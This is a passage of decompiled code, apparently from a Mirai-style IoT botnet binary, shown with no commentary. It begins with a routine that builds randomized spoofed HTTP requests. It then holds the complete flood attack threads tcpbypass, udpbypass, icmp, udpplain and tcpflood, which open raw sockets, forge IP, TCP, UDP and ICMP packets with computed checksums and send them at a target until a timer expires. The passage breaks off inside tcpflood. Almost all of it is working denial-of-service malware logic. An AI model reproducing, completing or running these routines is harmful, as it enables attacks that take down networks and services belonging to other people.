    local_30 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2214;
  }
  else {
    local_30 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2220;
  }
  uVar4 = rand_next();
  puVar15 = *(undefined **)(PTR_PTR_0008ff24 + (uVar4 % 0xc) * 4 + -0x1d74);
  puVar9 = auStack_d8;
  uVar4 = rand_next();
  if (uVar4 % 100 < 0x2d) {
    uVar4 = rand_next();
    uVar4 = uVar4 % 0xe;
    puVar11 = PTR_PTR_0008ff24 + -0x1eb8;
LAB_000223d8:
    (*(code *)PTR_snprintf_0008feec)
              (puVar9,0xa0,PTR_DAT_0008ffd0 + -0x5494,*(undefined4 *)(puVar11 + uVar4 * 4));
  }
  else {
    if (uVar4 % 100 < 0x46) {
      uVar4 = rand_next();
      uVar4 = uVar4 & 7;
      puVar11 = PTR_PTR_0008ff24 + -0x1ed8;
      goto LAB_000223d8;
    }
    uVar14 = 0x3f;
    uVar4 = rand_next();
    uVar5 = *(undefined4 *)(PTR_PTR_0008ff24 + (uVar4 & 7) * 4 + -0x1ef8);
    uVar4 = rand_next();
    if ((uVar4 & 1) == 0) {
      uVar14 = 0x26;
    }
    uVar7 = rand_next();
    (*(code *)PTR_snprintf_0008feec)
              (puVar9,0xa0,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2154,uVar5,uVar14,
               uVar7);
  }
  bVar2 = false;
  if (bVar1) {
    uVar4 = rand_next();
    if ((uVar4 & 1) == 0) {
      uVar4 = rand_next();
      uVar5 = rand_next();
      uVar12 = rand_next();
      bVar2 = false;
      puVar11 = (undefined *)
                (*(code *)PTR_snprintf_0008feec)
                          (auStack_198,0xc0,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x211c,
                           uVar4 % 9999999,uVar5,uVar12 & 1);
    }
    else {
      local_2c = rand_next();
      uVar5 = rand_next();
      (*(code *)PTR___time64_0008ff40)(0);
      puVar11 = (undefined *)
                (*(code *)PTR_snprintf_0008feec)
                          (auStack_198,0xc0,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2140,
                           local_2c,uVar5,extraout_v1);
      bVar2 = bVar1;
    }
  }
  else {
    puVar11 = (undefined *)0x0;
  }
  local_38[0] = 0;
  puVar10 = local_30;
  iVar6 = http_emit_constprop_0
                    (param_1,0x800,local_38,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x20f0,
                     puVar13,puVar9,local_30);
  if (iVar6 == 0) {
    iVar6 = http_emit_constprop_0
                      (param_1,0x800,local_38,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x20e4,puVar15,puVar9,
                       puVar10);
    if (iVar6 != 0) {
      return 0xffffffff;
    }
    uVar4 = rand_next();
    uVar5 = *(undefined4 *)(PTR_PTR_0008ff24 + (uVar4 % 10) * 4 + -0x1d9c);
    iVar6 = http_emit_constprop_0
                      (param_1,0x800,local_38,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x20d8,uVar5,puVar9,puVar10)
    ;
    if (iVar6 != 0) {
      return 0xffffffff;
    }
    uVar4 = rand_next();
    uVar4 = uVar4 % 100;
    if (uVar4 < 0x2d) {
      puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x20c4;
LAB_00022780:
      iVar6 = http_emit_constprop_0(param_1,0x800,local_38,puVar13,uVar5);
    }
    else {
      if (uVar4 < 0x3c) {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x204c;
        goto LAB_00022780;
      }
      if (0x4a < uVar4) {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2010;
        goto LAB_00022780;
      }
      uVar4 = rand_next();
      if ((uVar4 & 1) == 0) {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x386c;
      }
      else {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2208;
      }
      iVar6 = http_emit_constprop_0
                        (param_1,0x800,local_38,
                         PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2020,puVar13);
    }
    if (iVar6 != 0) {
      return 0xffffffff;
    }
    uVar4 = rand_next();
    iVar6 = http_emit_constprop_0
                      (param_1,0x800,local_38,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2064,
                       *(undefined4 *)(PTR_PTR_0008ff24 + (uVar4 & 7) * 4 + -0x1dbc));
    puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
    if (iVar6 != 0) {
      return 0xffffffff;
    }
    if (uVar3 == 0) {
      uVar4 = rand_next();
      if (uVar4 % 3 == 0) goto LAB_00022a50;
      puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x3684;
    }
    else {
      uVar4 = rand_next();
      if (uVar4 % 0xf == 0) {
LAB_00022a50:
        puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x3598;
      }
      else {
        puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21f4;
      }
    }
    iVar6 = http_emit_constprop_0(param_1,0x800,local_38,puVar13 + -0x1fc0,puVar8);
    if (iVar6 != 0) {
      return 0xffffffff;
    }
    uVar4 = rand_next();
    uVar12 = 0x4b;
    if (uVar3 == 0) {
      uVar12 = 0x28;
    }
    if (uVar4 % 100 < uVar12) {
      puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21e0;
    }
    else {
      puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21d4;
    }
    iVar6 = http_emit_constprop_0
                      (param_1,0x800,local_38,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1fa8,puVar13);
    if (iVar6 != 0) {
      return 0xffffffff;
    }
    uVar3 = rand_next();
    if (uVar3 % 3 == 0) {
      uVar3 = rand_next();
      puVar13 = (undefined *)(uVar3 % 0xe10);
      iVar6 = http_emit_constprop_0
                        (param_1,0x800,local_38,
                         PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1f94,puVar13);
      if (iVar6 != 0) {
        return 0xffffffff;
      }
    }
    uVar3 = rand_next();
    if (((uVar3 & 1) == 0) &&
       (iVar6 = http_emit_constprop_0
                          (param_1,0x800,local_38,
                           PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1f78,puVar13),
       iVar6 != 0)) {
      return 0xffffffff;
    }
    uVar3 = rand_next();
    uVar3 = uVar3 & 3;
    if (uVar3 == 0) {
      if (bVar1) {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21cc;
      }
      else {
        uVar3 = rand_next();
        if ((uVar3 & 1) == 0) {
          puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21b8;
        }
        else {
          puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21c4;
        }
      }
      puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1f58;
LAB_00022b34:
      iVar6 = http_emit_constprop_0(param_1,0x800,local_38,puVar8,puVar13);
      if (iVar6 != 0) {
        return 0xffffffff;
      }
    }
    else {
      if (uVar3 == 1) {
        uVar3 = rand_next();
        if ((uVar3 & 1) == 0) {
          puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21a4;
        }
        else {
          puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21b0;
        }
        puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -8000;
        goto LAB_00022b34;
      }
      if (uVar3 == 2) {
        uVar3 = rand_next();
        if ((uVar3 & 1) == 0) {
          puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2190;
        }
        else {
          puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x219c;
        }
        puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1f28;
        goto LAB_00022b34;
      }
    }
    if (bVar1) {
      uVar3 = rand_next();
      if ((uVar3 & 1) == 0) {
        iVar6 = http_emit_constprop_0
                          (param_1,0x800,local_38,
                           PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1ef8,puVar15);
        goto LAB_00022d24;
      }
    }
    else {
      uVar3 = rand_next();
      if ((uVar3 & 1) == 0) {
        uVar3 = rand_next();
        if ((uVar3 & 1) == 0) {
          puVar9 = PTR_DAT_0008ffd0 + -0x4814;
        }
        else {
          puVar9 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2184;
        }
        iVar6 = http_emit_constprop_0
                          (param_1,0x800,local_38,
                           PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1f10,puVar15,puVar9);
LAB_00022d24:
        puVar13 = puVar15;
        if (iVar6 != 0) {
          return 0xffffffff;
        }
      }
    }
    uVar3 = rand_next();
    if (uVar3 % 3 == 0) {
      puVar13 = (undefined *)rand_next();
      puVar9 = (undefined *)rand_next();
      puVar10 = (undefined *)rand_next();
      iVar6 = http_emit_constprop_0
                        (param_1,0x800,local_38,
                         PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1ee4,puVar13,puVar9,
                         puVar10);
      if (iVar6 != 0) {
        return 0xffffffff;
      }
    }
    if (bVar1) {
      if (bVar2) {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x41ac;
      }
      else {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2178;
      }
      iVar6 = http_emit_constprop_0
                        (param_1,0x800,local_38,
                         PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1eb4,puVar13,puVar9,
                         puVar10);
      if (iVar6 != 0) goto LAB_000224d8;
      puVar13 = puVar11;
      iVar6 = http_emit_constprop_0
                        (param_1,0x800,local_38,
                         PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1ea0,puVar11,puVar9,
                         puVar10);
      if (iVar6 != 0) {
        return 0xffffffff;
      }
    }
    iVar6 = http_emit_constprop_0
                      (param_1,0x800,local_38,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1f5c,puVar13,puVar9,
                       puVar10);
    uVar5 = 0xffffffff;
    if ((((iVar6 == 0) && (uVar5 = local_38[0], bVar1)) && (puVar11 != (undefined *)0x0)) &&
       (iVar6 = http_emit_constprop_0
                          (param_1,0x800,local_38,PTR_DAT_0008ffd0 + -0x5494,auStack_198,puVar9,
                           puVar10), uVar5 = local_38[0], iVar6 != 0)) {
      uVar5 = 0xffffffff;
    }
  }
  else {
LAB_000224d8:
    uVar5 = 0xffffffff;
  }
  return uVar5;
}

// ---- tcpbypass_thread @ 00022e34 ----
undefined4 tcpbypass_thread(undefined4 *param_1)

{
  undefined2 uVar4;
  int iVar1;
  int iVar2;
  uint uVar3;
  int extraout_v1;
  uint extraout_v1_00;
  int *piVar5;
  int iVar6;
  int *piVar7;
  undefined4 uVar8;
  int iVar9;
  int *piVar10;
  uint uVar11;
  undefined1 auStack_1058 [2048];
  int local_858;
  ushort auStack_852 [509];
  int local_458 [128];
  int local_258 [128];
  undefined2 local_58;
  undefined2 uStack_56;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  int local_48;
  undefined2 *local_44;
  code *local_40;
  int local_3c;
  code *local_38;
  uint local_34;
  undefined *local_30;
  
  uVar8 = *param_1;
  uVar4 = *(undefined2 *)(param_1 + 1);
  (*(code *)PTR___time64_0008ff40)(0);
  local_44 = &local_58;
  local_50 = 0;
  local_4c = 0;
  uStack_56 = 0;
  local_58 = 2;
  iVar6 = param_1[2];
  local_54 = uVar8;
  uVar4 = (*(code *)PTR_htons_0008ff00)(uVar4);
  _local_58 = CONCAT22(local_58,uVar4);
  piVar10 = local_258;
  local_40 = (code *)(PTR_LAB_0008feb0 + -0xd44);
  iVar9 = 0;
  piVar5 = piVar10;
  do {
    iVar1 = (*local_40)();
    if (iVar1 < 0) {
      if (iVar9 == 0) {
        return 0;
      }
      break;
    }
    iVar9 = iVar9 + 1;
    *piVar5 = iVar1;
    piVar5 = piVar5 + 1;
  } while (iVar9 != 0x80);
  local_34 = iVar6 + extraout_v1;
  local_38 = (code *)(PTR_LAB_0008feb0 + 0x224c);
  local_30 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1e88;
  do {
    piVar5 = &local_858;
    do {
      (*(code *)PTR___time64_0008ff40)(0);
      if (local_34 <= extraout_v1_00) {
LAB_00022ffc:
        iVar6 = 0;
        do {
          if (-1 < *piVar10) {
            (*(code *)PTR_close_0008fecc)();
          }
          iVar6 = iVar6 + 1;
          piVar10 = piVar10 + 1;
        } while (iVar6 < iVar9);
        return 0;
      }
      iVar6 = 0;
      iVar1 = 0;
      piVar7 = piVar10;
      do {
        if (*piVar7 < 0) {
          iVar2 = (*local_40)();
          if (-1 < iVar2) {
            *piVar7 = iVar2;
            goto LAB_00022fa8;
          }
        }
        else {
LAB_00022fa8:
          iVar2 = *piVar7;
          (*(code *)PTR_connect_0008ff04)(iVar2,local_44,0x10);
          (&local_858)[iVar6 * 2] = iVar2;
          *(undefined4 *)(&stack0xfffff7ac + iVar6 * 8) = 0x40000;
          local_458[iVar6] = iVar1;
          iVar6 = iVar6 + 1;
        }
        iVar1 = iVar1 + 1;
        piVar7 = piVar7 + 1;
      } while (iVar1 < iVar9);
      if (iVar6 == 0) goto LAB_00022ffc;
      uVar3 = rand_next();
      iVar1 = (*(code *)PTR_poll_000900a0)(piVar5,iVar6,uVar3 % 0x14 + 5);
      piVar7 = local_458;
    } while (iVar1 < 1);
    local_48 = 0;
    do {
      iVar1 = *piVar7;
      local_3c = iVar1 * 4;
      if (-1 < local_258[iVar1]) {
        iVar2 = *piVar5;
        if ((*(ushort *)((int)piVar5 + 6) & 0x38) == 0) {
          if ((*(ushort *)((int)piVar5 + 6) & 4) != 0) {
            iVar1 = (*local_38)(auStack_1058);
            if (0 < iVar1) {
              uVar3 = rand_next();
              uVar3 = uVar3 % 6 - 1;
              if (uVar3 < 5) {
                uVar8 = (*(code *)(self_path + *(int *)(local_30 + uVar3 * 4) + 0xbe8))();
                return uVar8;
              }
              (*(code *)PTR_send_00090038)(iVar2,auStack_1058,iVar1,0x4040);
            }
            uVar3 = rand_next();
            for (uVar11 = 0; uVar11 != (uVar3 & 3); uVar11 = uVar11 + 1) {
              iVar1 = (*local_38)(auStack_1058);
              if (0 < iVar1) {
                (*(code *)PTR_send_00090038)(iVar2,auStack_1058,iVar1,0x4040);
              }
            }
            (*(code *)PTR_close_0008fecc)(iVar2);
            *(undefined4 *)((int)local_258 + local_3c) = 0xffffffff;
          }
        }
        else {
          (*(code *)PTR_close_0008fecc)(iVar2);
          local_258[iVar1] = -1;
        }
      }
      piVar7 = piVar7 + 1;
      local_48 = local_48 + 1;
      piVar5 = piVar5 + 2;
    } while (local_48 < iVar6);
  } while( true );
}

// ---- checksum_generic @ 000233e8 ----

uint checksum_generic(ushort *param_1,uint param_2)

{
  uint uVar1;
  ushort *puVar2;
  
  uVar1 = 0;
  for (puVar2 = param_1; 1 < (int)param_1 + (param_2 - (int)puVar2); puVar2 = puVar2 + 1) {
    uVar1 = uVar1 + *puVar2;
  }
  if (param_2 - 1 == (param_2 & 0xfffffffe)) {
    uVar1 = uVar1 + *(byte *)((int)param_1 + (param_2 & 0xfffffffe) + 1);
  }
  uVar1 = (uVar1 >> 0x10) + (uVar1 & 0xffff);
  return ~((uVar1 >> 0x10) + uVar1) & 0xffff;
}

// ---- udpbypass_thread @ 00023454 ----
undefined4 udpbypass_thread(undefined4 *param_1)

{
  ushort uVar1;
  int iVar2;
  uint uVar3;
  undefined2 uVar6;
  int iVar4;
  void *__ptr;
  int *piVar5;
  undefined1 uVar7;
  int extraout_v1;
  uint extraout_v1_00;
  undefined1 *puVar8;
  int iVar9;
  int iVar10;
  undefined4 uVar11;
  int iVar12;
  undefined4 *puVar13;
  int iVar14;
  undefined4 *puVar15;
  undefined4 local_268 [128];
  undefined4 local_68;
  undefined4 local_64;
  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48 [2];
  uint local_40;
  undefined4 *local_3c;
  undefined4 *local_38;
  undefined4 local_34;
  int local_30;
  
  uVar1 = *(ushort *)(param_1 + 1);
  uVar11 = *param_1;
  (*(code *)PTR___time64_0008ff40)(0);
  local_40 = param_1[2];
  local_58 = 0x20000;
  local_3c = local_48;
  local_38 = local_268;
  local_50 = 0;
  local_4c = 0;
  iVar12 = 0x80;
  iVar14 = 0;
  local_54 = uVar11;
  do {
    iVar2 = (*(code *)PTR_socket_0008fefc)(2,1,0);
    if (-1 < iVar2) {
      local_64 = 0;
      local_60 = 0;
      local_5c = 0;
      local_68._2_2_ = 0;
      local_68._0_2_ = 2;
      uVar3 = rand_next();
      uVar6 = (*(code *)PTR_htons_0008ff00)(uVar3 % 0xfc00 + 0x400 & 0xffff);
      local_68 = CONCAT22(local_68._0_2_,uVar6);
      local_64 = 0;
      iVar4 = (*(code *)PTR_bind_00090048)(iVar2,&local_68,0x10);
      if (iVar4 < 0) {
        (*(code *)PTR_close_0008fecc)(iVar2);
      }
      else {
        local_48[0] = 0x400000;
        (*(code *)PTR_setsockopt_0008ff44)(iVar2,0xffff,0x1001,local_3c,4);
        fcntl(iVar2,4,0x80);
        piVar5 = local_38 + iVar14;
        iVar14 = iVar14 + 1;
        *piVar5 = iVar2;
      }
    }
    iVar12 = iVar12 + -1;
  } while (iVar12 != 0);
  if (iVar14 != 0) {
    __ptr = malloc(0x5dc);
    puVar13 = local_268;
    if (__ptr == (void *)0x0) {
      iVar12 = 0;
      do {
        iVar12 = iVar12 + 1;
        (*(code *)PTR_close_0008fecc)(*puVar13);
        puVar13 = puVar13 + 1;
      } while (iVar14 != iVar12);
    }
    else {
      local_40 = local_40 + extraout_v1;
      local_38 = (undefined4 *)(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1e74);
      local_34 = 0x7fffffff;
      while ((*(code *)PTR___time64_0008ff40)(0), extraout_v1_00 < local_40) {
        local_3c = (undefined4 *)PTR_checksum_generic_000900fc;
        iVar12 = 0;
        puVar15 = puVar13;
        do {
          uVar3 = rand_next();
          if ((uVar3 & 7) == 0) {
            uVar3 = rand_next();
            iVar10 = uVar3 % 0x1c1 + 0x40;
            uVar3 = rand_next();
            local_30 = (uVar3 & 7) + 4;
            iVar2 = 0;
            do {
              uVar7 = rand_next();
              puVar8 = (undefined1 *)((int)__ptr + iVar2);
              iVar2 = iVar2 + 1;
              *puVar8 = uVar7;
            } while (iVar2 < local_30);
            iVar9 = iVar10 - local_30;
            *(undefined4 *)((int)__ptr + 4) = 0x4765616d;
            iVar2 = local_30;
          }
          else {
            uVar3 = (uVar3 & 7) - 1;
            if (uVar3 < 6) {
              uVar11 = (*(code *)(self_path + *(int *)((int)local_38 + uVar3 * 4) + 0xbe8))();
              return uVar11;
            }
            uVar3 = rand_next();
            iVar10 = uVar3 % 0x1c1 + 0x40;
            uVar3 = rand_next();
            iVar2 = (uVar3 & 7) + 4;
            iVar4 = 0;
            do {
              local_30 = iVar4;
              uVar3 = rand_next();
              iVar4 = local_30 + 1;
              *(char *)((int)__ptr + local_30) = (char)(uVar3 % 0x5f) + ' ';
              iVar9 = iVar10 - iVar2;
            } while (iVar4 < iVar2);
          }
          rand_str((int)__ptr + iVar2,iVar9);
          uVar3 = rand_next();
          uVar3 = uVar3 % 100;
          if (uVar3 < 0xf) {
            uVar3 = rand_next();
            iVar2 = uVar3 % 3 + 1;
          }
          else if (uVar3 < 0x1e) {
            uVar3 = rand_next();
            iVar2 = (uVar3 & 0x1f) + 0x20;
          }
          else if (uVar3 < 0x32) {
            uVar3 = rand_next();
            iVar2 = (uVar3 & 0x3f) + 0x40;
          }
          else if (uVar3 < 0x46) {
            uVar3 = rand_next();
            iVar2 = (uVar3 & 0x3f) + 0x80;
          }
          else {
            iVar2 = 0xff;
            if (uVar3 < 0x55) {
              uVar3 = rand_next();
              iVar2 = uVar3 % 0x37 + 200;
            }
          }
          uVar11 = *puVar15;
          local_68 = iVar2;
          (*(code *)PTR_setsockopt_0008ff44)(uVar11,0,2,&local_68,4);
          uVar3 = (uint)uVar1;
          if (uVar1 == 0) {
            uVar3 = rand_next(0);
            uVar3 = uVar3 % 0xfc00 + 0x400 & 0xffff;
          }
          iVar12 = iVar12 + 1;
          uVar6 = (*(code *)PTR_htons_0008ff00)(uVar3);
          local_58 = CONCAT22(local_58._0_2_,uVar6);
          (*(code *)PTR_sendto_00090010)(uVar11,__ptr,iVar10,0x4040,&local_58,0x10);
          puVar15 = puVar15 + 1;
        } while (iVar14 != iVar12);
      }
      free(__ptr);
      iVar12 = 0;
      do {
        iVar12 = iVar12 + 1;
        (*(code *)PTR_close_0008fecc)(*puVar13);
        puVar13 = puVar13 + 1;
      } while (iVar14 != iVar12);
    }
  }
  return 0;
}

// ---- icmp_thread @ 00023e0c ----
undefined4 icmp_thread(undefined4 *param_1)

{
  undefined *puVar1;
  int iVar2;
  undefined2 uVar4;
  uint uVar3;
  int extraout_v1;
  uint extraout_v1_00;
  undefined4 extraout_v1_01;
  int iVar5;
  undefined4 uVar6;
  short sVar7;
  undefined1 local_5c0;
  undefined1 local_5bf;
  undefined2 local_5be;
  undefined2 local_5bc;
  undefined2 local_5ba;
  undefined4 local_5b8;
  undefined4 local_5b4;
  undefined1 auStack_5b0 [1384];
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38 [2];
  undefined4 local_30;
  
  uVar6 = *param_1;
  (*(code *)PTR___time64_0008ff40)(0);
  iVar5 = param_1[2];
  iVar2 = (*(code *)PTR_socket_0008fefc)(2,3,1);
  if (-1 < iVar2) {
    local_38[0] = 0x400000;
    (*(code *)PTR_setsockopt_0008ff44)(iVar2,0xffff,0x1001,local_38,4);
    local_40 = 0;
    local_3c = 0;
    local_48 = 0x20000;
    local_44 = uVar6;
    uVar4 = rand_next();
    puVar1 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
    sVar7 = 0;
    while ((*(code *)PTR___time64_0008ff40)(0), extraout_v1_00 < (uint)(iVar5 + extraout_v1)) {
      (*(code *)PTR_memset_0008fea8)(&local_5c0,0,0x54e);
      (*(code *)PTR___time64_0008ff40)(0);
      local_30 = extraout_v1_01;
      uVar3 = rand_next();
      local_30 = (*(code *)PTR_htonl_00090100)(local_30);
      local_5b4 = (*(code *)PTR_htonl_00090100)(uVar3 % 1000000);
      local_5b8 = local_30;
      rand_str(auStack_5b0,0x53e);
      uVar3 = rand_next();
      local_5bf = 0;
      local_5c0 = puVar1[uVar3 % 6 - 0x1e20];
      local_5bc = (*(code *)PTR_htons_0008ff00)(uVar4);
      local_5ba = (*(code *)PTR_htons_0008ff00)(sVar7);
      local_5be = 0;
      local_5be = checksum_generic(&local_5c0,0x54e);
      (*(code *)PTR_sendto_00090010)(iVar2,&local_5c0,0x54e,0x40,&local_48,0x10);
      sVar7 = sVar7 + 1;
    }
    (*(code *)PTR_close_0008fecc)(iVar2);
  }
  return 0;
}

// ---- checksum_tcpudp @ 000240b8 ----

uint checksum_tcpudp(int param_1,ushort *param_2,int param_3,int param_4)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  
  uVar1 = *(uint *)(param_1 + 0xc);
  uVar4 = *(uint *)(param_1 + 0x10);
  iVar3 = 0;
  for (; 1 < param_4; param_4 = param_4 + -2) {
    iVar3 = iVar3 + (uint)*param_2;
    param_2 = param_2 + 1;
  }
  if (param_4 == 1) {
    iVar3 = iVar3 + (uint)*(byte *)param_2;
  }
  uVar2 = (*(code *)PTR_htons_0008ff00)(*(undefined1 *)(param_1 + 9));
  uVar1 = (uVar4 >> 0x10) + param_3 + (uVar1 >> 0x10) + (uVar1 & 0xffff) + (uVar4 & 0xffff) + iVar3;
  while( true ) {
    uVar2 = uVar2 + uVar1;
    uVar1 = uVar2 >> 0x10;
    if (uVar1 == 0) break;
    uVar2 = uVar2 & 0xffff;
  }
  return ~uVar2 & 0xffff;
}

// ---- udpplain_thread @ 00024190 ----
undefined4 udpplain_thread(undefined4 *param_1)

{
  ushort uVar1;
  int iVar2;
  undefined4 uVar3;
  undefined2 uVar6;
  uint uVar4;
  uint uVar5;
  ushort uVar7;
  int extraout_v1;
  uint extraout_v1_00;
  int iVar8;
  undefined4 uVar9;
  undefined4 local_68;
  uint local_64;
  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38 [2];
  code *local_30;
  
  uVar1 = *(ushort *)(param_1 + 1);
  uVar9 = *param_1;
  (*(code *)PTR___time64_0008ff40)(0);
  iVar8 = param_1[2];
  iVar2 = (*(code *)PTR_socket_0008fefc)(2,3,0xff);
  if (-1 < iVar2) {
    local_38[0] = 1;
    (*(code *)PTR_setsockopt_0008ff44)(iVar2,0,3,local_38,4);
    local_3c = 0x400000;
    (*(code *)PTR_setsockopt_0008ff44)(iVar2,0xffff,0x1001,&local_3c,4);
    uVar3 = get_local_ip();
    local_64 = 0;
    local_60 = 0;
    local_5c = 0;
    local_58 = 0;
    local_54 = 0;
    local_50 = 0;
    local_68 = 0x45000000;
    uVar6 = (*(code *)PTR_htons_0008ff00)(0x1c);
    local_68 = CONCAT22(local_68._0_2_,uVar6);
    local_60 = CONCAT22(0x4011,local_60._2_2_);
    local_4c = 0x20000;
    local_30 = (code *)PTR_checksum_generic_000900fc;
    local_64 = local_64 & 0xffff0000;
    local_44 = 0;
    local_40 = 0;
    local_5c = uVar3;
    local_58 = uVar9;
    local_48 = uVar9;
    while ((*(code *)PTR___time64_0008ff40)(0), extraout_v1_00 < (uint)(iVar8 + extraout_v1)) {
      uVar4 = (uint)uVar1;
      if (uVar1 == 0) {
        uVar4 = rand_next();
        uVar4 = uVar4 % 0xfffe + 1 & 0xffff;
      }
      uVar5 = rand_next();
      uVar6 = rand_next();
      uVar6 = (*(code *)PTR_htons_0008ff00)(uVar6);
      local_64 = CONCAT22(uVar6,local_64._2_2_);
      local_60 = local_60 & 0xffff0000;
      uVar6 = (*local_30)(&local_68,0x14);
      local_60 = CONCAT22(local_60._0_2_,uVar6);
      uVar6 = (*(code *)PTR_htons_0008ff00)(uVar5 % 0xfbff + 0x400 & 0xffff);
      local_54._0_2_ = uVar6;
      uVar6 = (*(code *)PTR_htons_0008ff00)(uVar4);
      local_54 = CONCAT22(local_54._0_2_,uVar6);
      uVar7 = (*(code *)PTR_htons_0008ff00)(8);
      local_50 = (uint)uVar7 << 0x10;
      uVar9 = (*(code *)PTR_htons_0008ff00)(8);
      uVar6 = checksum_tcpudp(&local_68,&local_54,uVar9,8);
      local_50 = CONCAT22(local_50._0_2_,uVar6);
      uVar6 = (*(code *)PTR_htons_0008ff00)(uVar4);
      local_4c = CONCAT22(local_4c._0_2_,uVar6);
      (*(code *)PTR_sendto_00090010)(iVar2,&local_68,0x1c,0x40,&local_4c,0x10);
    }
    (*(code *)PTR_close_0008fecc)(iVar2);
  }
  return 0;
}

// ---- tcpflood_thread @ 000244d0 ----
undefined4 tcpflood_thread(undefined4 *param_1)

{
  ushort uVar1;
  int iVar2;
  undefined4 uVar3;
  uint uVar4;
  uint uVar5;
  undefined2 uVar6;
  int extraout_v1;
  uint extraout_v1_00;
  int iVar7;
  undefined4 uVar8;
  undefined1 local_70 [2];
  undefined2 local_6e;
  undefined2 local_6c;
  undefined2 local_6a;
  undefined2 local_68;
  undefined2 local_66;
  undefined4 local_64;
  undefined4 local_60;
  undefined2 local_5c;
  undefined2 local_5a;
  undefined4 local_58;
  undefined4 local_54;
  ushort local_50;
  undefined2 local_4e;
  undefined2 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  code *local_30;
  undefined2 *local_2c;
  
  uVar8 = *param_1;
  uVar1 = *(ushort *)(param_1 + 1);
  (*(code *)PTR___time64_0008ff40)(0);
  iVar7 = param_1[2];
  iVar2 = (*(code *)PTR_socket_0008fefc)(2,3,0xff);
  if (-1 < iVar2) {
    local_34 = 1;
    (*(code *)PTR_setsockopt_0008ff44)(iVar2,0,3,&local_34,4);
    local_38 = 0x400000;
    (*(code *)PTR_setsockopt_0008ff44)(iVar2,0xffff,0x1001,&local_38,4);
    uVar3 = get_local_ip();
    (*(code *)PTR_memset_0008fea8)(local_70,0,0x28);
    local_70[0] = 0x45;
    local_6e = (*(code *)PTR_htons_0008ff00)(0x28);
    local_68 = 0x4006;
    local_50 = local_50 & 0xfc0 | 0x5002;
    local_48 = 0x20000;
    local_30 = (code *)PTR_checksum_generic_000900fc;
    local_2c = &local_5c;
    local_6a = 0;
    local_40 = 0;
    local_3c = 0;
    local_64 = uVar3;
    local_60 = uVar8;
    local_44 = uVar8;
    while ((*(code *)PTR___time64_0008ff40)(0), extraout_v1_00 < (uint)(iVar7 + extraout_v1)) {
      uVar4 = (uint)uVar1;
      if (uVar1 == 0) {
        uVar4 = rand_next();
        uVar4 = uVar4 % 0xfffe + 1 & 0xffff;
      }
      uVar5 = rand_next();
      uVar6 = rand_next();
      local_6c = (*(code *)PTR_htons_0008ff00)(uVar6);
      local_66 = 0;
      local_66 = (*local_30)(local_70,0x14);
      local_5c = (*(code *)PTR_htons_0008ff00)(uVar5 % 0xfbff + 0x400 & 0xffff);
      local_5a = (*(code *)PTR_htons_0008ff00)(uVar4);
      uVar8 = rand_next();
